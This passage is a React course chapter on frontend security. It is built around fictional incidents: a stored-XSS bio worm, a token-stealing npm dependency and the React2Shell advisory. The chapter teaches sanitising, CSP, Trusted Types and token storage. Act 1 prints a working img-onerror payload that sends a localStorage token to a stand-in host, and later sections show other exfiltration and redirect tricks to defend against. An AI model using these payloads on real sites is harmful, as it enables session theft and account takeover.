---
title: Chapter 15 · Frontend security
track: React
date: 2026-12-01
summary: How PulseStream survived a creator bio that ran code, an npm dependency that stole tokens and the real React2Shell advisory of December 2025, covering JSX escaping, DOMPurify, URL checks, CSP with nonces, Trusted Types, token storage and the BFF, CSRF and Server Actions, RSC-specific risks and supply-chain hygiene.
---

## In short

React protects you from most cross-site scripting **by default**. The dangerous part is what you opt out of: `dangerouslySetInnerHTML`, user-supplied URLs, spread props, the tokens you leave lying in `localStorage`, and the hundreds of npm packages that run inside your page with full power. In this chapter, PulseStream gets hit three times in a month: a creator bio that runs code, a poisoned dependency that steals tokens, and the real **React2Shell** advisory (CVE-2025-55182, 3 December 2025). You'll learn the browser threat model, sanitising, CSP, Trusted Types, the BFF pattern, CSRF, Server Function hardening and supply-chain hygiene, and you'll leave with a drill you can run the next time a CVSS 10 lands on a Wednesday morning.

> **Go deeper:** the [Security and Identity track](#sec-story) goes past the browser: the [BFF and token-handler pattern](#sec-oauth-flows/h-the-bff-and-token-handler-pattern-tokens-never-reach-the-browser), the [OWASP web and API risks](#sec-owasp-web-api), and [SBOMs and supply-chain incident response](#sec-devsecops/h-sbom-the-ingredients-label).

## The crisis

### Act 1: the bio that ran code

**Late in year 3. A Tuesday, 20:47.**

Tejas is on his sofa with a plate of dal-chawal, the on-call laptop closed beside him. Nothing has paged in nine days. Within two hours, a few hundred characters of somebody's bio will force 2,914 sessions to sign out, and Ishaan will be drafting an apology.

Three months earlier, Avni shipped a small, lovely feature: **rich bios**. Creators could finally use bold text, italics and links to their shops on their profile. Mihir built the editor in two days. The editor produced HTML, Sid's API stored the HTML, and the profile page rendered it like this:

```tsx
// PulseStream Web: creator profile, the version that shipped
<div className="bio" dangerouslySetInnerHTML={{ __html: creator.bioHtml }} />
```

The pull request had a single comment, from Mihir himself: "The API checks the length, so we're fine?" Nobody answered. It worked. Creators loved it.

At 20:47, an account created that afternoon saved this bio:

```html
<p>Restocks every Friday! <b>DM for early access</b></p>
<script>alert("hello")</script>
<img src="x" style="display:none"
     onerror="new Image().src='https://cdn-metrics.example/p?t='+encodeURIComponent(localStorage.getItem('ps_access_token'))">
```

**20:52.** The same account comments under Anushka's Drop teaser: "restock link in my bio". The teaser has 2.3 million views.

**21:04.** Kunal, in Pune, taps the profile. The `<script>` tag does nothing at all: browsers never run scripts that are inserted through `innerHTML`. But the image has `src="x"`, which fails to load, so its `onerror` handler runs. Kunal's access token travels to a server PulseStream has never heard of.

**21:19.** The attacker's server starts *using* the stolen tokens. Each token posts the same "restock link in my bio" comment under the newest Drop of whichever creator that victim follows. Every new comment sends more viewers to the profile. It's a worm.

Here's the loop that made it one:

```mermaid
sequenceDiagram
  participant X as New attacker account
  participant API as PulseStream API
  participant V as Viewer browser
  participant S as Attacker server
  X->>API: save a bio with an img onerror payload
  X->>API: comment restock link in my bio
  loop every new viewer
    V->>API: open the profile
    API-->>V: bio HTML, rendered with dangerouslySetInnerHTML
    V->>V: the image fails to load, so onerror runs
    V->>S: the access token from localStorage
    S->>API: post the same comment with the stolen token
    Note over V,API: the comment lands under a Drop the victim follows
  end
```

**21:31.** Sid's comment API fires an alert: comments from long-established accounts are up 40×, and they all have identical text.

**21:38.** Nikhil pages the web on-call. Tejas joins the bridge.

**21:44.** Mihir, keen to help, pushes a hot-fix:

```ts
// The first "fix". It does nothing useful.
const cleaned = bioHtml.replace(/<script.*?<\/script>/gi, "");
```

It deploys at 21:58. The worm keeps spreading. Tejas, gently: "The script tag was never the attack. It was a decoy. The image's `onerror` attribute is the attack, and there are hundreds of attributes and tags like it. You can't regex your way out of HTML."

**22:06.** Sid wipes the attacker's bio server-side and bans the account. New infections stop, but the tokens already stolen keep working.

**22:21.** Tejas ships the real stopgap: bios render as plain text, `{creator.bioText}`, until a proper fix lands.

**22:40.** Sid revokes every session belonging to the 1,140 accounts that posted the worm comment, and forces sign-out for all 2,914 sessions that viewed the profile. PayFlex checkout requires a fresh confirmation, so no money moved. The cost was trust, a very long night, and a statement from Ishaan the next morning.

In the war room, Ira stares at the profile component. "I thought React escapes everything."

"It does," says Tejas. "Unless you tell it not to. We told it not to. The prop is literally called *dangerously*."

### Act 2: the dependency that read our tokens

**Nine days later. Thursday, 11:20.**

After the bio incident, Tejas added a **Content Security Policy** to both apps, in **Report-Only** mode: the browser reports violations but doesn't block anything yet. Dhruv checks the report stream every morning. Today it's strange.

PulseBoard, the creator dashboard, is reporting `connect-src` violations: something is calling `https://telemetry-cdn.example`, a domain nobody recognises. The report's `source-file` field isn't an injected script. It's PulseBoard's **own bundle**: `/assets/vendor-3f9a1c.js`.

By 11:45, Dhruv finds it. A tiny colour-utility package, five levels deep under the charting tooltip helper, published a new patch version on Monday. On Tuesday, Mihir ran `npm install` to add a date picker. That regenerated the lockfile, and a dozen transitive dependencies moved to newer versions inside their `^` ranges. The pull request showed 1,400 changed lockfile lines. Nobody read them. Nobody ever does.

The new patch version waited 30 seconds after loading, scanned `localStorage` for any key matching `token`, `auth` or `session`, and sent the values out. PulseBoard stored each creator's API token in `localStorage` under `pb_token`, "so new tabs stay signed in".

**11:52.** Dhruv reverts the lockfile and redeploys. Exposure window: about 46 hours. Sessions affected: 6,800 creators, including Anushka.

Payout changes need step-up multi-factor authentication, which Sid had added a year earlier, so the stolen tokens could read analytics but couldn't move money. Aarav still had to email 6,800 creators.

"The CSP saw everything," says Dhruv, "and stopped nothing. Report-Only."

Ira writes on the whiteboard: *Two incidents. One root cause: any JavaScript on our page can read our tokens. Ours, the attacker's, a dependency's.* "I want tokens out of the browser."

### Act 3: React2Shell

**Wednesday, 3 December 2025, 08:55.** This part is real history.

Nikhil reads the React team's advisory on his phone:
- **CVE-2025-55182**, CVSS **10.0**, the maximum score.
- **Unauthenticated remote code execution** through **Server Function endpoints**.
- It affects the React Server Components packages `react-server-dom-webpack`, `react-server-dom-parcel` and `react-server-dom-turbopack`, in React 19.0, 19.1.0–19.1.1 and 19.2.0.
- It reaches **every framework that bundles them**, including Next.js 15 and 16.

PulseStream Web has been on Next.js for months, with Server Actions for Follow and checkout ([Chapter 12](#react-server-components)).

**09:05.** War room: Parth, Dhruv, Nikhil, Gauri and you.

"We don't even have `react-server-dom-webpack` in `package.json`," says Parth.

"`npm ls` says it isn't installed," Dhruv adds.

"Next.js ships its own copy inside the `next` package," you say. "Your framework *is* your React server. Check the Next.js advisory, not just React's."

**09:40.** The inventory is done. PulseStream Web is affected. The creator-onboarding microsite (Next.js 15) is affected. PulseBoard, a Vite SPA with no Server Components, is not.

**09:50.** Gauri adds a temporary WAF rule at Azure Front Door as a stopgap. Everyone agrees it's only a stopgap.

**10:25.** Parth's patched build is live on a Static Web Apps preview environment. Kriti's Playwright smoke suite is green.

**11:10.** Production deploy. **11:30:** verified. The build ID on the live site matches the patched build, and the SBOM diff shows the patched Next.js release.

Then comes the part that teaches the real lesson. On **11 December 2025**, follow-up advisories land: **CVE-2025-55184** and **CVE-2025-67779** (denial of service) and **CVE-2025-55183** (source-code exposure). The first patched versions (19.0.1, 19.1.2, 19.2.1) closed the remote-code-execution hole but were still exposed to these new issues in the same code. Patch again. On **26 January 2026**, **CVE-2026-23864** (denial of service) arrives. Patch again. The patched baselines become **19.0.4, 19.1.5 and 19.2.4**, and later releases.

PulseStream's side of it, from the first read to the last patch:

```mermaid
timeline
  title React2Shell at PulseStream
  section 3 December 2025
    08.55 : Nikhil reads the advisory
    09.05 : War room opens
    09.40 : Inventory done, PulseStream Web and the onboarding microsite affected
    09.50 : Temporary WAF rule at Front Door
    10.25 : Patched build on a preview environment, smoke suite green
    11.10 : Production deploy
    11.30 : Verified by build ID and SBOM diff
  section Follow-ups
    11 December 2025 : Three more CVEs, patch again
    26 January 2026 : CVE-2026-23864, patch again
```

At the post-mortem, Ira writes three questions:
1. Why could a creator's bio run code in a viewer's browser?
2. Why could code we never wrote read our users' tokens?
3. Why did it take 35 minutes just to find out which apps contained the vulnerable code?

By the end of this chapter, you'll have an answer to all three.

> **Aha!** Each incident hit a different layer: **content** (stored XSS), **dependencies** (supply chain) and **the server runtime** (an RSC vulnerability). Frontend security isn't one fix. It's a stack of layers, each designed to assume the one above it will fail.

## How it works in plain English

### The browser threat model: who can run code on your page?

**In plain English:** everything that runs on your page can do everything your page can do. Frontend security asks two questions: what gets to run here, and what can it reach if something bad runs anyway?

**The everyday analogy:** picture your page as a **flat-share**. Everyone who has a key can open every cupboard. Your React code has a key. Every npm package in your bundle has a key. An analytics script from a third-party CDN has a key. And if an attacker manages to inject a script, they get a key too. Inside one **origin** (scheme + host + port, like `https://www.pulsestream.example`), all JavaScript has **exactly the same power**. There's no "trusted code" and "untrusted code" once it's running. Where the analogy breaks: in a real flat-share you'd notice a stranger in the kitchen. A poisoned dependency runs from your own bundle file, so nothing in DevTools marks it as a stranger.

The **same-origin policy** protects you from *other* origins: a script on `evil.example` can't read your DOM or your `localStorage`. But it does nothing about code running *inside* your origin.

```mermaid
flowchart LR
  subgraph Page["Your page: one origin, one JavaScript realm"]
    App["Your React code"]
    Deps["npm dependencies<br/>hundreds of packages"]
    Injected["Injected script<br/>via XSS"]
    Store["localStorage<br/>sessionStorage<br/>readable cookies"]
  end
  Attacker["Attacker"] -->|"stored content: bios, comments"| Injected
  Attacker -.->|"poisoned package release"| Deps
  App --> Store
  Deps --> Store
  Injected --> Store
  Store -.->|"exfiltration"| Evil["Attacker server"]
  Other["Other website"] -.->|"CSRF: forged request"| API["PulseStream API"]
  Other -.->|"clickjacking: framed page"| Page
```

What attackers want from a frontend:
- **Tokens and session cookies**, to act as the user from somewhere else.
- **Actions in the page**: post, follow, buy or change settings while the victim's tab is open.
- **Personal data** shown on screen: addresses, emails, order history.
- **Your server**, if the frontend framework also runs on a server (hello, React2Shell).

How they get in:

| Door | Example at PulseStream | Main defence |
|---|---|---|
| Content other users wrote | Rich bios, comments, Drop descriptions | JSX escaping, sanitising, CSP |
| Links and URLs | `?returnTo=` parameters, creator website links | Protocol and origin checks |
| Your dependencies | The colour-utility package | Lockfiles, review, CSP `connect-src`, keeping tokens out of JS |
| Other websites | A forged "follow" form, a framed checkout | SameSite cookies, Origin checks, `frame-ancestors` |
| The server runtime | React2Shell | Patching fast, WAF as a stopgap, validating every input |

**A real-life worked example: who could read Kunal's token at 21:04?** PulseStream's own code: yes. The colour-utility package: yes. The bio's `onerror` handler: yes. A page on `evil.example` in another tab: no, though it can make his browser *send* requests. None of the three that could is "a hacker on another site". Origin, not authorship, decides power.

> **Boundary check:** the same-origin policy limits **reading**, not **sending**. Another site can still make the browser send requests to you (CSRF) or frame your page (clickjacking). And origin isn't site: `shop.pulsestream.example` and `www.pulsestream.example` are different origins but the same site, which matters for cookies.

**Edge cases and exceptions:**

- **A forgotten subdomain.** A DNS record left pointing at a deleted resource can be claimed by someone else, who can then set cookies for the parent domain. Use `__Host-` cookies and delete DNS records with their resources.
- **Browser extensions** have more power than your page, and you can't defend against a malicious one. Keep money movement behind step-up checks, as Sid did for payouts.

### XSS in three flavours

**In plain English:** XSS is someone else's code running as if it were yours. The flavour tells you where it hides, and so who has to fix it.

**The everyday analogy:** a poisoned dish. **Stored** is poison in the pantry: every diner gets it. **Reflected** is poison on an order slip the kitchen copies onto the plate: only whoever was tricked into handing it over. **DOM-based** is the waiter adding it at the table, unseen by the kitchen. Where the analogy breaks: the kitchen really is blind here, because the part of a URL after `#` is never sent to the server, so logs and a WAF never see it.

**Cross-site scripting (XSS)** means an attacker gets their JavaScript to run in your page, under your origin. It comes in three flavours:

| Flavour | Where the payload lives | PulseStream example |
|---|---|---|
| **Stored** | In your database, served to every viewer | The bio worm in Act 1 |
| **Reflected** | In a URL, echoed back by the server into the HTML | A search page that prints `?q=` into server-rendered HTML without escaping |
| **DOM-based** | In the URL or storage, written into the DOM by *client-side* code | `element.innerHTML = location.hash.slice(1)` in a "share" widget |

Stored XSS is the most dangerous, because one payload hits everyone who views the content. DOM-based XSS is the one React developers create most often, because it lives entirely in frontend code: a ref, an `innerHTML`, a third-party widget.

**A real-life worked example: who notices first?** The stored bio reached 2,914 sessions, and Sid's comment API noticed 44 minutes after the bio was saved. A reflected `?q=` payload would show up in server logs and the WAF. A DOM-based `#share=` payload shows up only in CSP or Trusted Types reports, because the server never sees it.

> **Boundary check:** the flavours describe **delivery**, not **damage**. A reflected XSS on a signed-in page can do everything a stored one can, for the people it reaches.

**Edge cases and exceptions:**

- **Mutation XSS.** A sanitiser and the browser can parse the same string differently once it's re-serialised. Keep the sanitiser current, and never edit HTML after sanitising it.
- **Dormant payloads.** Fixing the write path doesn't clean old rows. Sanitise on render too, or backfill and prove it with a query.

### What JSX escaping protects, and what it doesn't

**In plain English:** React writes your values into the page as words to display, never as instructions to follow, unless you use an escape hatch.

**The everyday analogy:** a court stenographer types exactly what the witness says. If the witness shouts "strike that from the record!", it gets typed, not obeyed. `dangerouslySetInnerHTML` hands the witness the keyboard. Where the analogy breaks: a URL isn't words to display. The browser *acts* on an `href` when it's clicked.

When you write `{creator.bio}` in JSX, React doesn't build an HTML string. It creates a **text node** and sets its text. The browser never parses the value as HTML, so `<img onerror=...>` shows up on screen as literal characters. The same applies to attribute values: React sets them through DOM APIs, so a quote character can't "break out" of an attribute.

```text
Text path (safe):
{bio}
  -> document.createTextNode(bio)
  -> shown as characters
  -> nothing executes

HTML path (dangerous):
dangerouslySetInnerHTML={{ __html: bio }}
  -> element.innerHTML = bio
  -> parsed by the HTML parser
  -> event handlers and SVG can run
```

That's why React is safe by default. The holes are the places where you hand React something it treats as **code or as a location**, not as text:

1. **`dangerouslySetInnerHTML`**. React passes the string straight to `innerHTML`. Anything in it is parsed.
2. **URLs** in `href`, `src`, `action` and `formAction`. A link to `javascript:fetch(...)` runs code when it's clicked. React has warned about `javascript:` URLs since 16.9, and newer versions block them in some attributes. But don't rely on that: it doesn't cover `data:` URLs, URLs you assign to `window.location`, or URLs you pass to third-party libraries. Check react.dev for the exact behaviour of your version.
3. **Spreading untrusted objects as props**. `<div {...JSON.parse(widgetConfig)} />` looks harmless. But JSON can contain the key `dangerouslySetInnerHTML` with an `__html` value, or an `href`. Never spread data you don't control.
4. **Escape hatches around React**: a ref plus `el.innerHTML = ...`, `eval`, `new Function`, `setTimeout` with a string, `document.write`, and Markdown libraries with raw HTML switched on.
5. **Hand-rolled script tags in server-rendered HTML**. If you inline data with `<script dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }} />`, a value containing `</script>` closes your tag early and starts a new one. Frameworks escape their own payloads. Yours you must escape yourself: replace `<` with `\u003c`.

> **Watch out!** A `<script>` inserted with `innerHTML` doesn't run. That's why Mihir's regex felt reasonable and why it was useless. Event-handler attributes (`onerror`, `onload`, `onfocus` with `autofocus`), SVG elements, `<iframe srcdoc>` and dozens of other tricks *do* run. Blocklists lose. Allow-lists, applied by a real HTML parser, win.

> **Legacy vs modern:** Escaping hasn't changed since React's first release: class components and `ReactDOM.render` escaped text the same way. What changed is the surface. Server rendering, Server Components and Server Functions added a server you have to protect, and the npm tree under a typical app grew from dozens of packages to over a thousand.

**A real-life worked example: a viewer names themselves like an image tag.** In a chat row, `{c.author}` makes one text node, and Kunal sees the literal characters. In an avatar's `title`, it's an attribute value: harmless. In an old "mentions" widget that uses a ref and `el.innerHTML`, it becomes a real `img` element and its handler runs. Same string, same app: only the escape hatch turned a name into a program.

> **Boundary check:** escaping is **context-specific**. React escapes for HTML text and attributes. It doesn't make a value safe inside a URL, a CSS value, an inline `script` block or a database query.

**Edge cases and exceptions:**

- **`srcDoc` on an `iframe` is HTML.** Treat it exactly like `innerHTML`, and add the `sandbox` attribute.
- **Markdown components** are usually safe by default and become unsafe when someone enables a raw-HTML plugin "for embeds". Put the plugin list under code review.

> **Mini-challenge:** Which of these are safe when `u` comes from another user? (a) `<p>{u.name}</p>` (b) `<a href={u.website}>` (c) `<img alt={u.name} src={u.avatarUrl} />` (d) `<Card {...u.cardProps} />` (e) `<p title={u.bio}>`

<details><summary>Answer</summary>

(a) and (e) are safe: text and an ordinary attribute value are escaped. (b) is unsafe without a protocol check: `javascript:` or `data:` links. (c) is mostly safe for scripts, because images don't execute `javascript:` URLs, but it can still leak the viewer's IP and Referer to a tracking server, so allow-list image hosts with CSP `img-src`. (d) is unsafe: the object could carry `dangerouslySetInnerHTML`, `href` or a `style` you didn't expect.

</details>

### Sanitising rich text with DOMPurify

**In plain English:** if you must show HTML a user wrote, run it through a filter that keeps a short list of harmless tags and throws everything else away.

The best rich-text bug is the one you design away. In order of preference:

1. **Don't accept HTML at all.** Plain text with automatic link detection covers most "bio" features.
2. **Store a structured format**, such as a small Markdown subset or a JSON document tree from an editor like Lexical, TipTap or ProseMirror, and render it to React elements yourself. React then escapes everything, because you never produce HTML.
3. **Accept HTML, but sanitise it** with a real parser-based sanitiser and a strict **allow-list**.

**DOMPurify** is the standard sanitiser for option 3. Here's how it works:
1. It parses the string with the browser's own HTML parser, so it sees the same tree the browser would.
2. It walks every node and removes any element or attribute that isn't on your allow-list.
3. It checks URL attributes against an allowed-protocol pattern.
4. It serialises the clean tree back to a string (or to a `TrustedHTML` object, as you'll see below).

On the server there is no browser DOM, so you give DOMPurify one from **jsdom** (or use a wrapper package such as `isomorphic-dompurify` that does it for you).

**Sanitise twice: on write and on render.**
- **On write (server)**: the database never stores a payload, and every consumer (the iOS app, emails, search snippets) benefits.
- **On render (client or Server Component)**: old rows written before the fix, rows written by another service, and future sanitiser improvements are covered too.

**The everyday analogy:** it's like a restaurant that washes vegetables when they're delivered *and* again before they're cooked. The second wash costs little and catches what the first one missed. Where the analogy breaks: today's perfect wash can miss tomorrow's dirt. Sanitisers learn new tricks, and the render-time wash applies them to old rows.

The two washes, with everything that reads the stored bio:

```mermaid
flowchart LR
  ed["Creator saves a bio"] --> w["Sanitise on write<br/>server, DOMPurify allow-list"]
  w --> db[("Stored bio HTML")]
  old["Rows from before the fix<br/>or from another service"] --> db
  db --> ios["iOS app"]
  db --> mail["Emails and<br/>search snippets"]
  db --> r["Sanitise on render<br/>Server Component or SafeRichText"]
  r --> page["Profile page"]
```

> **Watch out!** Keep DOMPurify updated. Sanitisers fight an arms race against browser parsing quirks (search for "mutation XSS"). An old sanitiser version is a known hole.

**A real-life worked example: Act 1's bio, through the shared allow-list.** Add a link with a `javascript:` `href` to see every outcome:

| Input piece | Output |
|---|---|
| `p` and `b` with the restock text | Kept |
| `script` and its contents | Removed, contents too |
| `img` with `onerror` | Removed: `img` isn't on the list |
| `a` with a `javascript:` `href` | Kept, `href` stripped; the hook adds `target` and `rel` |

The creator keeps the formatting. Kunal gets a bold line and a dead link. Nobody gets a token.

> **Boundary check:** a sanitiser makes HTML safe for **this** browser context only. Email templates and native web views have their own parsers. And clean HTML can still be a lie: a tidy link to a scam shop passes every sanitiser.

**Edge cases and exceptions:**

- **Sanitise, then modify, is unsafe.** Cutting sanitised HTML to 200 characters for a snippet can slice a tag in half. Truncate the text, or sanitise after truncating.
- **Size before parsing.** A 5 MB bio blocks the main thread. Cap the length first, as `SafeRichText` does.

### URLs: validate the protocol yourself

**In plain English:** a link is an instruction to the browser, "go here" or sometimes "run this". Check which before you pass it on.

**The everyday analogy:** a hotel concierge books taxis to street addresses, and refuses an envelope marked "take me wherever this says". Where the analogy breaks: some schemes, like `data:`, carry the whole destination inside themselves.

Any user-supplied URL needs two checks:
- **For links**: is the **protocol** one you allow (`https:`, `http:`, `mailto:`)?
- **For redirects**: is the **destination your own origin**?

Parse with the `URL` constructor instead of using a regex. The URL parser normalises the tricks attackers rely on: leading spaces, embedded tabs and newlines (`java\tscript:`), mixed case and backslashes. After parsing, `url.protocol` is exactly what the browser will act on.

**Open redirects** deserve a special mention. Your login page takes `?returnTo=/drops/42` so users land back where they started. If it accepts `?returnTo=https://pulsestream-login.example`, an attacker sends phishing emails with a link to *your real domain* that bounces victims to *their* fake page. Only accept paths that resolve to your own origin. Watch for `//evil.example` (a protocol-relative URL) and `/\evil.example` (browsers treat the backslash like a slash).

**A real-life worked example: six inputs through the two checks** in the production code below.

| Input | Result |
|---|---|
| `https://anushka-shop.example` | Link allowed |
| `java` + tab + `script:...` | Parser drops the tab: `javascript:`, rejected |
| `anushka-shop.example` (no scheme) | Unparseable: shown as plain text |
| `/drops/42?tab=chat` as `returnTo` | Kept |
| `//evil.example` or `/\evil.example` | Fallback `/` |
| `https://pulsestream-verify.example` | Not a path: fallback `/` |

The no-scheme row is a product bug: the editor should add `https://` as the creator types.

> **Boundary check:** a protocol check proves a link is a web link, not that its destination is honest. Scam destinations need reputation checks, `rel="nofollow ugc"` and a report button.

**Edge cases and exceptions:**

- **Look-alike domains.** The URL parser converts hosts written in other scripts to their `xn--` form, so show `url.hostname` when you tell users where a link goes.
- **Server-side redirects** must use the same `safeRedirectPath`. The year-4 phishing war story came through a path that didn't.

### CSP: the bouncer at the door

**In plain English:** a list you send with every page saying "only these scripts, images and connections are allowed". The browser enforces it, even against code already inside the page.

A **Content Security Policy** is a response header that tells the browser which sources of scripts, styles, images and connections your page is allowed to use. **The everyday analogy:** think of it as a **bouncer with a guest list**. Even if an attacker sneaks a script into the HTML, the bouncer won't let it run unless it's on the list. Where the analogy breaks: the bouncer checks who comes in, not what an invited guest does inside. A poisoned dependency in your own bundle *is* on the list.

The directives that matter most:

| Directive | What it controls | PulseStream setting |
|---|---|---|
| `script-src` | Which scripts may run | Nonces plus `'strict-dynamic'` for Next.js, `'self'` for the Vite SPA |
| `connect-src` | Where `fetch`, XHR and WebSockets may connect | Own API, Application Insights ingestion, Entra sign-in |
| `img-src` | Image sources | Own origin, the media CDN, `data:` |
| `frame-ancestors` | Who may put your page in an iframe | `'none'` (anti-clickjacking) |
| `base-uri` | Where `<base>` may point | `'self'` |
| `form-action` | Where forms may submit | `'self'` |
| `object-src` | Plugins | `'none'` |
| `report-to` / `report-uri` | Where violations are reported | The CSP report endpoint |

**Nonces.** A **nonce** is a random value generated fresh for every response. The server puts it in the CSP header (`script-src 'nonce-R4nd0m'`) and on every legitimate script tag (`nonce="R4nd0m"`). An injected script doesn't know this response's nonce, so it doesn't run. `'strict-dynamic'` then lets scripts that a trusted script loads also run, so code-split chunks work without listing every file.

```mermaid
sequenceDiagram
  participant B as Browser
  participant P as proxy.ts
  participant N as Next.js render
  B->>P: GET /creators/anushka
  P->>P: generate a fresh random nonce
  P->>N: forward request with CSP header carrying the nonce
  N-->>B: HTML with framework scripts tagged with the nonce, plus CSP header
  B->>B: run scripts whose nonce matches
  B->>B: block the injected script and send a report
```

**Nonces in Next.js 16.** You generate the nonce in **`proxy.ts`** (the file that replaced `middleware.ts` in Next.js 16 and runs on Node.js). You set the CSP on both the request and the response. Next.js reads the nonce from the request's CSP header during server rendering and applies it to its own framework scripts automatically. There's a catch, spelled out in the Next.js CSP guide: **nonces require dynamic rendering**. A page generated at build time can't carry a per-request nonce, so static optimisation and ISR don't apply to those pages, and the docs note that Partial Prerendering is incompatible with nonce-based CSP. Next.js also has **experimental** hash-based support through Subresource Integrity, which keeps static generation. Check the guide for your version before you choose.

**CSP for a Vite SPA on Static Web Apps.** PulseBoard is static files, so there's no server to mint a nonce per request. You don't need one: Vite's production build loads your code from external files (`<script type="module" src="/assets/index-abc123.js">`), so `script-src 'self'` works as long as you add no inline scripts. Set the header once in `staticwebapp.config.json` under `globalHeaders`. If you *must* inline a script, allow it by its SHA-256 **hash**.

**`connect-src` is your exfiltration fence.** Act 2's poisoned package ran *from your own origin*, so `script-src 'self'` allowed it. What caught it was `connect-src`: the browser refused (or, in Report-Only mode, reported) the connection to an unknown host. A tight `connect-src` turns "steal the token" into "steal the token and fail to send it anywhere".

> **Try this yourself:** Open any production site, open DevTools, go to **Network**, select the document request and read its `content-security-policy` response header. Then paste it into a CSP evaluator (search for "CSP Evaluator"). Most policies you'll find contain `'unsafe-inline'` in `script-src`, which disables most of the protection.

**Roll out in two steps.** Ship `Content-Security-Policy-Report-Only` first, watch the reports for a week or two, fix the violations, then switch to the enforcing header. PulseStream's mistake wasn't Report-Only. It was *staying* in Report-Only with nobody owning the switch.

**A real-life worked example: Act 2 under two headers.** In Report-Only, the vendor chunk loaded, its `fetch` to `telemetry-cdn.example` went out, a report was filed, and tokens leaked for about 46 hours. Under the same policy, enforcing, the chunk still loads (it's `'self'`), but the `fetch` is blocked and the same report arrives with nothing stolen. One word in a header name was the difference between a postmortem and an anecdote.

> **Boundary check:** CSP is a seatbelt for when XSS already exists; it doesn't fix the bug. There's no widely supported directive that restricts top-level navigation, so a script that sets `location.href` with a token in the URL isn't stopped by `connect-src`.

**Edge cases and exceptions:**

- **Two policies intersect.** If the app sends a CSP and a Front Door rule adds another, the browser enforces both. Set it in one place.
- **Report floods.** One noisy browser extension on 100,000 browsers can send millions of reports. Rate-limit and sample the endpoint, and filter extension sources.

> **Mini-challenge:** PulseBoard's CSP is enforcing. A new poisoned package gives up on `fetch` and creates an image whose `src` is `https://telemetry-cdn.example/p?t=` plus a token. Blocked? And if it sets `window.location` instead?

<details><summary>Answer</summary>

The image is blocked by `img-src`, which allows only `'self'`, `data:` and the media CDN. The navigation isn't blocked by CSP at all, though it's very visible: the dashboard suddenly leaves for another site. That's why the real fix is having no token in JavaScript. Since the move to Static Web Apps auth, there isn't one.

</details>

### Trusted Types: type-checking the dangerous sinks

**In plain English:** the browser refuses to turn a plain string into HTML or script unless it went through code you approved.

CSP decides *which scripts* may run. **Trusted Types** go one level deeper and protect the **DOM sinks**: the APIs that turn strings into code or markup, such as `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `script.src` and `eval`.

With the CSP directive `require-trusted-types-for 'script'`, those sinks **refuse plain strings**. They only accept typed objects (`TrustedHTML`, `TrustedScript`, `TrustedScriptURL`) created by a **policy** you registered. You name allowed policies with the `trusted-types` directive. **The everyday analogy:** the effect is like a building where the dangerous rooms only open with a key card, and only the sanitiser department issues key cards. Where the analogy breaks: a policy that returns its input unchanged issues key cards to everyone.

Why it's powerful: instead of auditing every `innerHTML` in your app *and every dependency*, you audit **one policy**. A forgotten `el.innerHTML = userText` in some widget throws an error (and sends a report) instead of executing.

**React 19.3 added Trusted Types support**, so a `TrustedHTML` value can flow through `dangerouslySetInnerHTML` under an enforcing policy. DOMPurify can return `TrustedHTML` directly with `RETURN_TRUSTED_TYPE: true`. This is shape only: check the React 19.3 release notes and DOMPurify's docs for the details, and check MDN for current browser support. Browsers that don't support Trusted Types simply ignore the directive, so treat it as an extra layer, not a replacement for sanitising.

**A real-life worked example: the share widget.** An old share widget runs `el.innerHTML = location.hash.slice(1)`. In Kriti's staging test, Report-Only Trusted Types let it run but filed a report naming the sink and the file. Enforcing, the assignment throws a `TypeError`: the widget breaks and nothing runs. The report told Tejas which widget to replace before enforcement day.

> **Boundary check:** Trusted Types guard DOM **sinks**, not data. They don't check ordinary link URLs, can't fix a policy that sanitises badly, and are ignored by browsers without support.

**Edge cases and exceptions:**

- **Libraries create their own policies.** Each name must appear in `trusted-types`, or creation throws. Inventory them during Report-Only.
- **A `default` policy** catches every plain-string assignment: a fine migration crutch, a dangerous permanent fix.

### Where tokens live: memory, localStorage or cookies

**In plain English:** a token lets whoever holds it act as the user. Where you keep it decides who else can pick it up.

**The everyday analogy:** hotel keys. `localStorage` is the key under the doormat. In memory is the key in your pocket while you're awake. An `HttpOnly` cookie is reception holding the key and opening your door when they see you. Where the analogy breaks: anyone already in your room (an XSS) can still ask reception to open doors while you're there.

Here's the uncomfortable truth from Act 2: **if JavaScript can read a token, every script on the page can read it.**

| Storage | Readable by injected JS? | Survives reload? | Sent automatically? | Main risk |
|---|---|---|---|---|
| `localStorage` | Yes | Yes, forever | No | Any XSS or dependency can steal it and use it for a long time |
| `sessionStorage` | Yes | Per tab | No | Same theft, smaller window |
| In-memory variable | Harder (scripts can still hook `fetch` while the page is open) | No | No | Lost on reload, so you need silent renewal |
| `HttpOnly` cookie | **No** | Yes | Yes, to its own site | CSRF, so you need SameSite and Origin checks |

An `HttpOnly` cookie can't be read by JavaScript at all. Add `Secure` (HTTPS only), `SameSite=Lax` or `Strict`, and the `__Host-` name prefix (which forces `Secure`, `Path=/` and no `Domain`, so a subdomain can't overwrite it).

> **Aha!** Be precise about what `HttpOnly` buys you. If an attacker runs script in your page, they can still make requests **from that page** while the tab is open, and the browser attaches the cookie. What they *can't* do is **steal** the credential and use it from their own server for days. Token storage doesn't prevent XSS. It decides the **blast radius** after XSS happens. Act 2's dependency got 6,800 long-lived tokens. With cookies it would have got nothing it could take away.

**A real-life worked example: Act 2 with each storage choice.** Same package, same 46 hours, same 6,800 creators. With `localStorage`, it took 6,800 bearer tokens that worked from anywhere until they expired or were revoked. In memory, it would have had to hook `fetch` in open tabs. With an `HttpOnly` session cookie, there was nothing to take away.

> **Boundary check:** `HttpOnly` doesn't stop an XSS acting **inside** the session. And refresh tokens matter more than access tokens: a stolen one mints new access tokens for its whole life (see [refresh tokens: rotation and reuse detection](#sec-oauth-flows/h-refresh-tokens-rotation-and-reuse-detection)).

**Edge cases and exceptions:**

- **Cookies hold about 4 KB each** in common browsers. Large access tokens don't fit, one more reason to store a session ID in the cookie and tokens on the server.
- **Different sites break cookies.** If the API is on another registrable domain, browsers that block third-party cookies won't send them. Put the BFF on the app's own site.

### The BFF pattern: tokens never reach the browser

**In plain English:** a small server you own holds the keys, and the browser gets only a ticket that means "this is me again".

**The everyday analogy:** a hotel concierge who holds your theatre tickets and shows them at the door for you; your room card is useless outside the hotel. Where the analogy breaks: if the concierge (the BFF or its session store) is down, nobody gets in.

A **backend-for-frontend (BFF)** is a small server that belongs to one frontend. For security, its job is to be the OAuth client so that the browser doesn't have to be:
1. The BFF runs the sign-in flow with the identity provider as a **confidential client** (it has a secret, or better, a certificate or federated credential).
